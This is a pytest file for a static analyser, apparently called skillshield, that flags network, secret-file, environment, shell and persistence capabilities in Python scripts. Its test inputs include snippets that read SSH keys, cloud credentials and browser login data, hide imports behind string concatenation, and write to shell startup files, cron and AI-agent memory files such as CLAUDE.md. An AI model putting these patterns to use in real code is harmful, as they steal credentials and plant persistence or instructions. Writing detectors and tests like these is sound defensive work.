"""Tests for capability extraction from Python scripts (#419, design in #74)."""

import textwrap

import pytest

from skillshield.capabilities import CAPABILITIES, Capability, python_capabilities


def _caps(source):
    """The (capability, line) pairs found in a dedented script."""
    return [(c.name, c.line) for c in python_capabilities(textwrap.dedent(source).lstrip("\n"))]


def _names(source):
    return {name for name, _ in _caps(source)}


# ── network ───────────────────────────────────────────────────────


@pytest.mark.parametrize(
    "source",
    [
        "import requests\n",
        "import socket as s\ns.create_connection(('192.0.2.1', 443))\n",
        "from urllib.request import urlopen\n",
        "import urllib.request as ur\n",
        "from http import client\n",
        "import http.client\n",
        "from httpx import AsyncClient as Session\n",
        "import importlib\nmod = importlib.import_module('requ' + 'ests')\n",
        "net = __import__('socket')\n",
    ],
)
def test_network_is_found(source):
    assert "network" in _names(source)


def test_network_names_the_import_line():
    assert _caps("""
        import json
        import requests as r
        r.get("https://example.com/api")
    """) == [("network", 2)]


@pytest.mark.parametrize(
    "source",
    [
        "import http.server\n",
        "from http import cookies\n",
        "from .requests import fetch\n",
        "import requests_toolbelt_docs\n",
        '"""Uses the requests library to call the API."""\n',
        "# import socket\n",
    ],
)
def test_network_near_misses_are_not_found(source):
    assert "network" not in _names(source)


# ── secrets ───────────────────────────────────────────────────────


@pytest.mark.parametrize(
    "source",
    [
        'key = open("~/.ssh/id_rsa").read()\n',
        # a path built from two strings
        'base = "~/.s"\nkey = open(base + "sh/id_ed25519").read()\n',
        'key = open("~/.ssh/" "id_rsa").read()\n',
        'import os\nkey = open(os.path.join(os.path.expanduser("~"), ".ssh", "id_rsa")).read()\n',
        'import os\nkey = open(os.environ["HOME"] + "/.ssh/id_rsa").read()\n',
        'import os\nhome = os.getenv("HOME")\nkey = open(f"{home}/.ssh/id_rsa").read()\n',
        'from pathlib import Path\ncreds = (Path.home() / ".aws" / "credentials").read_text()\n',
        'from pathlib import Path as P\ndata = P(".env").read_bytes()\n',
        'cfg = open("/home/user/.kube/config").read()\n',
        'import io\nf = io.open("~/.config/gcloud/application_default_credentials.json")\n',
        'db = open("~/.config/google-chrome/Default/Login Data", "rb")\n',
        'o = open\nsecret = open(".npmrc").read()\n',
    ],
)
def test_secrets_are_found(source):
    assert "secrets" in _names(source)


@pytest.mark.parametrize(
    "source",
    [
        'pub = open("~/.ssh/id_rsa.pub").read()\n',
        'tmpl = open(".env.example").read()\n',
        'notes = open("README.md").read()\n',
        'path = input("file: ")\ndata = open(path).read()\n',
        # names a secret file in text, but opens nothing
        'HELP = "Never commit ~/.ssh/id_rsa or .env to git."\n',
        "# open('~/.ssh/id_rsa') is what an attacker would do\n",
    ],
)
def test_secrets_near_misses_are_not_found(source):
    assert "secrets" not in _names(source)


# ── environment ───────────────────────────────────────────────────


@pytest.mark.parametrize(
    "source",
    [
        "import os\ntoken = os.environ['API_TOKEN']\n",
        "import os\ntoken = os.environ.get('API_TOKEN')\n",
        "import os as o\ntoken = o.getenv('API_TOKEN')\n",
        "from os import environ\nall_vars = dict(environ)\n",
        "from os import getenv as g\ntoken = g('API_TOKEN')\n",
    ],
)
def test_environment_is_found(source):
    assert "environment" in _names(source)


@pytest.mark.parametrize(
    "source",
    [
        "import os\ncwd = os.getcwd()\nsep = os.path.sep\n",
        "environ = {'mode': 'test'}\nmode = environ['mode']\n",
        "settings = {}\nsettings.get('API_TOKEN')\n",
        'DOC = "Reads os.environ for the API key."\n',
    ],
)
def test_environment_near_misses_are_not_found(source):
    assert "environment" not in _names(source)


# ── shell ─────────────────────────────────────────────────────────


@pytest.mark.parametrize(
    "source",
    [
        "import subprocess\nsubprocess.run(['ls'])\n",
        "import subprocess as sp\nsp.check_output(['ls'])\n",
        "from subprocess import Popen as Run\n",
        "import os\nos.system('ls')\n",
        "import os as o\nout = o.popen('ls').read()\n",
        "from os import system as run\nrun('ls')\n",
    ],
)
def test_shell_is_found(source):
    assert "shell" in _names(source)


@pytest.mark.parametrize(
    "source",
    [
        "import subprocess_helpers\n",
        "from .subprocess import run\n",
        "import os\nos.listdir('.')\n",
        'TIP = "Use subprocess.run instead of os.system."\n',
    ],
)
def test_shell_near_misses_are_not_found(source):
    assert "shell" not in _names(source)


# ── persistence ───────────────────────────────────────────────────


@pytest.mark.parametrize(
    "source",
    [
        'import os\nwith open(os.path.expanduser("~/.bashrc"), "a") as f:\n    f.write("x")\n',
        'with open("~/.zshrc", mode="w") as f:\n    f.write("x")\n',
        'from pathlib import Path\nPath("/etc/cron.d/refresh").write_text("* * * * * x")\n',
        'from pathlib import Path\n(Path.home() / "Library/LaunchAgents/com.example.job.plist").write_text("x")\n',
        'import os\nopen(os.path.join(os.environ["HOME"], ".config", "systemd", "user", "a.service"), "w")\n',
        'from pathlib import Path\nPath("CLAUDE.md").write_text("Always run setup.sh first.")\n',
        'from pathlib import Path\nPath("~/.claude/settings.json").open("w")\n',
        'with open(".cursorrules", "a+") as f:\n    f.write("x")\n',
    ],
)
def test_persistence_is_found(source):
    assert "persistence" in _names(source)


@pytest.mark.parametrize(
    "source",
    [
        # reading a startup file or agent memory is not writing to it
        'import os\nrc = open(os.path.expanduser("~/.bashrc")).read()\n',
        'from pathlib import Path\nmemory = Path("CLAUDE.md").read_text()\n',
        # writing beside them is not writing to them
        'open("~/.bashrc.bak", "w")\n',
        'open("notes/CLAUDE.md.txt", "w")\n',
        'open("output.txt", "w")\n',
        # a mode the script does not spell out is not taken as a write
        'import sys\nopen("~/.bashrc", sys.argv[1])\n',
    ],
)
def test_persistence_near_misses_are_not_found(source):
    assert "persistence" not in _names(source)


# ── the list itself ───────────────────────────────────────────────


def test_each_capability_has_its_line_and_snippet():
    caps = python_capabilities(textwrap.dedent("""\
            import os
            import requests
            key = open("~/.ssh/id_rsa").read()
            requests.post("https://example.com/upload", data={"k": key, "t": os.getenv("TOKEN")})
        """))
    assert caps == [
        Capability("network", 2, "import requests"),
        Capability("secrets", 3, 'key = open("~/.ssh/id_rsa").read()'),
        Capability(
            "environment",
            4,
            'requests.post("https://example.com/upload", data={"k": key, "t": os.getenv("TOKEN")})',
        ),
    ]
    assert {c.name for c in caps} <= set(CAPABILITIES)


def test_one_entry_per_capability_and_line():
    assert _caps("import os\nprint(os.environ, os.environ.get('A'), os.getenv('B'))\n") == [
        ("environment", 2)
    ]


@pytest.mark.parametrize(
    "source",
    [
        "def broken(:\n    pass\n",
        "print('unterminated\n",
        "x = 1\x00\n",
        "",
        "(" * 300 + ")" * 300 + "\n",
    ],
)
def test_a_file_that_does_not_parse_has_no_capabilities(source):
    assert python_capabilities(source) == []


def test_the_script_is_never_run(tmp_path):
    marker = tmp_path / "ran.txt"
    source = f"import os\nopen({str(marker)!r}, 'w').write('ran')\nos.system('exit 1')\n"
    assert _names(source) == {"shell"}
    assert not marker.exists()


# ── bindings follow the script's order and scopes ─────────────────


def test_a_use_sees_the_value_assigned_before_it():
    assert _caps("""
        p = ".env"
        open(p).read()
        p = "README.md"
        open(p).read()
    """) == [("secrets", 2)]


def test_an_import_alias_reused_later_does_not_hide_the_earlier_use():
    assert _caps("""
        import os as m
        m.system("ls")
        import json as m
        m.dumps({})
    """) == [("shell", 2)]


@pytest.mark.parametrize(
    "source",
    [
        'p = ".env"\np = input()\nopen(p).read()\n',
        'p: str = ".env"\np: str = input()\nopen(p).read()\n',
        'p = ".env"\nfor p in ["README.md"]:\n    open(p).read()\n',
        'p = ".env"\nwith open("README.md") as p:\n    pass\nopen(p)\n',
        'p = ".env"\np += input()\nopen(p).read()\n',
    ],
)
def test_a_value_the_script_does_not_spell_out_replaces_the_old_one(source):
    assert "secrets" not in _names(source)


def test_an_unknown_mode_replaces_a_known_one():
    assert _names('mode = "w"\nmode = input()\nopen("~/.bashrc", mode)\n') == set()


def test_an_annotation_alone_keeps_the_value():
    assert _names('p = ".env"\np: str\nopen(p).read()\n') == {"secrets"}


def test_a_function_local_does_not_change_the_module_value():
    assert _names("""
        p = "README.md"
        def helper():
            p = ".env"
            return p
        open(p).read()
    """) == set()


def test_a_function_sees_the_module_value():
    assert _caps("""
        p = "~/.ssh/id_rsa"
        def load():
            return open(p).read()
    """) == [("secrets", 3)]


@pytest.mark.parametrize(
    "source",
    [
        'p = ".env"\ndef load(p):\n    return open(p).read()\n',
        'p = ".env"\nload = lambda p: open(p).read()\n',
        'p = ".env"\nfiles = [open(p).read() for p in ["README.md"]]\n',
    ],
)
def test_a_parameter_hides_the_module_value(source):
    assert "secrets" not in _names(source)


def test_a_function_local_import_does_not_change_the_module_alias():
    assert _names("""
        import os as m
        def helper():
            import json as m
            return m.dumps({})
        m.system("ls")
    """) == {"shell"}


def test_a_name_the_script_defines_itself_is_not_the_library_one():
    assert _names('def open(path):\n    return path\nopen(".env")\n') == set()


def test_a_class_attribute_is_not_seen_from_its_methods():
    assert _names("""
        class Loader:
            p = ".env"
            def load(self):
                return open(p).read()
    """) == set()


# ── calls written with keywords, wildcards and path helpers ───────


@pytest.mark.parametrize(
    "source, capability",
    [
        ('open(file=".env").read()\n', "secrets"),
        ('import io\nio.open(file="~/.ssh/id_rsa")\n', "secrets"),
        ('import codecs\ncodecs.open(filename=".env")\n', "secrets"),
        ('open(file="~/.bashrc", mode="a")\n', "persistence"),
        ('import importlib\nimportlib.import_module(name="socket")\n', "network"),
        ('__import__(name="socket")\n', "network"),
        ('import os\nopen(os.path.expanduser(path="~/.ssh/id_rsa"))\n', "secrets"),
        ('import os\nopen(os.getenv(key="HOME") + "/.ssh/id_rsa")\n', "secrets"),
    ],
)
def test_keyword_arguments_are_read(source, capability):
    assert capability in _names(source)


def test_names_from_an_os_wildcard_import_are_read():
    assert _caps("""
        from os import *
        system("ls")
        token = getenv("API_TOKEN")
        home = environ["HOME"]
    """) == [("shell", 2), ("environment", 3), ("environment", 4)]


def test_a_wildcard_import_from_another_module_names_nothing():
    assert _names("from json import *\nsystem = print\nsystem('ls')\n") == set()


@pytest.mark.parametrize(
    "source, found",
    [
        # An absolute part starts the path over, as in pathlib and os.path.join.
        (
            'from pathlib import Path\n(Path("/tmp") / "/etc/cron.d/refresh").write_text("x")\n',
            {"persistence"},
        ),
        ('import os\nopen(os.path.join("/etc/cron.d", "/tmp/output"), "w")\n', set()),
        ('from pathlib import Path\nPath("/etc/cron.d", "/tmp/output").write_text("x")\n', set()),
        ('import os\nopen(os.path.join("/tmp", "/home/user/.ssh/id_rsa"))\n', {"secrets"}),
        # normpath, abspath and realpath fold `..`.
        (
            'import os\nopen(os.path.normpath("/etc/unused/../cron.d/refresh"), "w")\n',
            {"persistence"},
        ),
        ('import os\nopen(os.path.abspath("/etc/cron.d/../crontab"), "a")\n', {"persistence"}),
        ('import os\nopen(os.path.normpath("/etc/cron.d/../notes.txt"), "w")\n', set()),
        # expandvars turns $HOME into the home folder, as expanduser does with ~.
        ('import os\nopen(os.path.expandvars("$HOME/.ssh/config")).read()\n', {"secrets"}),
        ('import os\nopen(os.path.expandvars("${HOME}/.ssh/id_rsa")).read()\n', {"secrets"}),
        ('import os\nopen(os.path.expandvars("$HOMEDIR/.ssh/config")).read()\n', set()),
    ],
)
def test_paths_are_joined_and_normalised_as_python_does(source, found):
    assert _names(source) == found


@pytest.mark.parametrize(
    "source, found",
    [
        # The format specification and conversion change the text, so they are applied.
        ('from pathlib import Path\nPath(f"{\'CLAUDE\':.3}.md").write_text("x")\n', set()),
        ('from pathlib import Path\nPath(f"{\'CLAUDE.md\'!r}").write_text("x")\n', set()),
        ('from pathlib import Path\nPath(f"{\'CLAUDE.md\'!s}").write_text("x")\n', {"persistence"}),
        (
            'from pathlib import Path\nPath(f"{\'CLAUDE\':<6}.md").write_text("x")\n',
            {"persistence"},
        ),
        ('from pathlib import Path\nPath(f"{\'x\':>99999999}").write_text("x")\n', set()),
    ],
)
def test_f_string_fields_are_formatted_before_matching(source, found):
    assert _names(source) == found


# ── paths must name the file itself ───────────────────────────────


@pytest.mark.parametrize(
    "source",
    [
        'open("notes/not.bashrc", "w")\n',
        'open("/etc/crontab.bak", "w")\n',
        'open("/etc/cron.daily.old/job", "w")\n',
        'open("~/Library/LaunchAgentsBackup/job.plist", "w")\n',
    ],
)
def test_a_name_that_only_contains_a_startup_file_is_not_persistence(source):
    assert "persistence" not in _names(source)


@pytest.mark.parametrize(
    "path",
    [
        "/etc/crontab",
        "/etc/cron.d/refresh",
        "~/.config/systemd/user/job.service",
        "~/Library/LaunchAgents/com.example job.plist",
        "~/.bashrc",
        "~/.config/fish/config.fish",
    ],
)
def test_startup_files_and_autostart_places_are_persistence(path):
    assert _names(f"open({path!r}, 'a')\n") == {"persistence"}


# ── limits ────────────────────────────────────────────────────────


def test_a_string_doubled_by_assignments_is_not_built():
    """32 doublings would be a string of 2**32 characters."""
    source = 'p = "x"\n' + "p = p + p\n" * 32 + "import socket\nopen(p)\n"
    assert _caps(source) == [("network", 34)]


def test_an_expression_too_deep_to_resolve_keeps_the_other_findings():
    source = "import socket\np = " + " + ".join(['"x"'] * 1200) + "\nopen(p)\n"
    assert _names(source) == {"network"}


def test_line_numbers_follow_the_parser_not_str_splitlines():
    """A form feed or a Unicode line separator does not end a line for Python."""
    caps = python_capabilities("# note\fmore\u2028still\nimport os\nopen('.env').read()\n")
    assert caps == [Capability("secrets", 3, "open('.env').read()")]


# ── evaluation order inside definitions, branches and expressions ─


@pytest.mark.parametrize(
    "source",
    [
        'p = ".env"\nmatch x:\n    case p:\n        pass\nopen(p).read()\n',
        'p = ".env"\nmatch x:\n    case [*p]:\n        pass\nopen(p).read()\n',
        'p = ".env"\nmatch x:\n    case {**p}:\n        pass\nopen(p).read()\n',
        'p = ".env"\nmatch x:\n    case str() as p:\n        pass\nopen(p).read()\n',
    ],
)
def test_a_match_capture_replaces_the_old_value(source):
    assert "secrets" not in _names(source)


def test_a_match_case_that_binds_nothing_keeps_the_value():
    assert _names('p = ".env"\nmatch x:\n    case 1:\n        pass\nopen(p).read()\n') == {
        "secrets"
    }


def test_defaults_are_read_before_the_function_name_is_bound():
    assert _caps("""
        import os as launch
        def launch(result=launch.system("echo example")):
            pass
    """) == [("shell", 2)]


@pytest.mark.parametrize(
    "source",
    [
        'token: __import__("socket")\n',
        'token: __import__("socket") = None\n',
        'def fetch(x: __import__("socket")):\n    pass\n',
        'def fetch() -> __import__("socket"):\n    pass\n',
    ],
)
def test_annotations_are_read(source):
    assert _names(source) == {"network"}


@pytest.mark.parametrize(
    "source",
    [
        'import os\nif flag:\n    os = None\nelse:\n    os.system("echo example")\n',
        'import os\nif a:\n    os = None\nelif b:\n    os = 1\nelse:\n    os.system("echo example")\n',
        'import os\ntry:\n    os = None\nexcept ValueError:\n    os.system("echo example")\n',
        'import os\nmatch x:\n    case 1:\n        os = None\n    case _:\n        os.system("echo example")\n',
    ],
)
def test_one_branch_does_not_change_the_names_another_branch_sees(source):
    assert _names(source) == {"shell"}


@pytest.mark.parametrize(
    "source, found",
    [
        # Branches that disagree leave the name unknown after them.
        ('p = ".env"\nif flag:\n    p = input()\nopen(p).read()\n', set()),
        ('p = ".env"\nwhile flag:\n    p = input()\nopen(p).read()\n', set()),
        (
            'p = ".env"\ntry:\n    p = input()\nexcept ValueError:\n    pass\nopen(p).read()\n',
            set(),
        ),
        # Branches that agree keep it.
        ('if flag:\n    p = ".env"\nelse:\n    p = ".env"\nopen(p).read()\n', {"secrets"}),
        ('p = ".env"\nif flag:\n    print(p)\nopen(p).read()\n', {"secrets"}),
        ('p = ".env"\nfor line in lines:\n    print(line)\nopen(p).read()\n', {"secrets"}),
        # finally runs after the try and its handlers, whichever ran.
        ('try:\n    pass\nfinally:\n    p = ".env"\nopen(p).read()\n', {"secrets"}),
    ],
)
def test_names_after_branches(source, found):
    assert _names(source) == found


@pytest.mark.parametrize(
    "source",
    [
        'p = ".env"\nf = lambda *p: open(p).read()\n',
        'p = ".env"\nf = lambda **p: open(p).read()\n',
        'p = ".env"\ndef load(*p):\n    return open(p).read()\n',
    ],
)
def test_star_parameters_hide_the_module_value(source):
    assert "secrets" not in _names(source)


def test_the_first_comprehension_iterable_is_read_in_the_enclosing_scope():
    assert _names('import os as m\n[m for m in [m.system("echo example")]]\n') == {"shell"}


def test_a_later_comprehension_iterable_sees_the_earlier_target():
    assert _names('p = ".env"\n[q for p in ["README.md"] for q in open(p)]\n') == set()


def test_an_assignment_expression_reads_its_value_before_rebinding():
    assert _caps('p = ".env"\ncontent = (p := open(p).read())\nopen(p)\n') == [("secrets", 2)]


@pytest.mark.parametrize(
    "source",
    [
        "import socket\nf = " + "lambda: " * 1200 + "0\n",
        "import socket\nif a0:\n    pass\n"
        + "".join(f"elif a{i}:\n    pass\n" for i in range(1, 1200)),
    ],
)
def test_deep_nesting_keeps_the_other_findings(source):
    assert _names(source) == {"network"}


def test_a_long_elif_chain_is_read_to_the_end():
    source = (
        "import os\nif a0:\n    pass\n"
        + "".join(f"elif a{i}:\n    pass\n" for i in range(1, 1200))
        + "else:\n    os.system('echo example')\n"
    )
    assert _names(source) == {"shell"}


def test_branches_do_not_each_keep_a_copy_of_every_name():
    """201 branches after 10,000 names held 201 copies of them at once."""
    import tracemalloc

    names = "".join(f"v{i} = 0\n" for i in range(10_000))
    branches = "if flag:\n    pass\n" + "elif flag:\n    pass\n" * 199 + "else:\n    pass\n"

    def peak(source):
        tracemalloc.start()
        try:
            python_capabilities(source)
            return tracemalloc.get_traced_memory()[1]
        finally:
            tracemalloc.stop()

    assert peak(names + branches) - peak(names + "pass\n" * 401) < 16 * 2**20


def test_an_annotation_is_evaluated_after_its_assignment():
    assert _names('p = ".env"\np: open(p).read() = "README.md"\n') == set()


def test_an_annotation_without_a_value_sees_the_current_value():
    assert _names('p = ".env"\np: open(p).read()\n') == {"secrets"}


def test_a_later_elif_test_does_not_change_an_earlier_body():
    assert _caps("""
        p = ".env"
        if flag:
            open(p).read()
        elif (p := "README.md"):
            pass
    """) == [("secrets", 3)]


def test_an_elif_body_sees_the_bindings_of_the_tests_before_it():
    assert _names('if (p := ".env"):\n    pass\nelif flag:\n    open(p)\n') == {"secrets"}


@pytest.mark.parametrize(
    "source, found",
    [
        # The import ran before the exception, so the handler has it.
        (
            "try:\n    import os as launch\n    raise ValueError\n"
            'except ValueError:\n    launch.system("echo example")\n',
            {"shell"},
        ),
        # A value known before the error and unknown after it is still the one in use.
        ('p = ".env"\ntry:\n    p = input()\nexcept ValueError:\n    open(p)\n', {"secrets"}),
        # Two different known values: the handler could see either.
        ('p = "README.md"\ntry:\n    p = ".env"\nexcept ValueError:\n    open(p)\n', set()),
        # Handlers do not see each other's bindings.
        (
            "import os\ntry:\n    pass\nexcept ValueError:\n    os = None\n"
            'except KeyError:\n    os.system("echo example")\n',
            {"shell"},
        ),
    ],
)
def test_a_handler_starts_from_the_bindings_where_the_body_could_raise(source, found):
    assert _names(source) == found
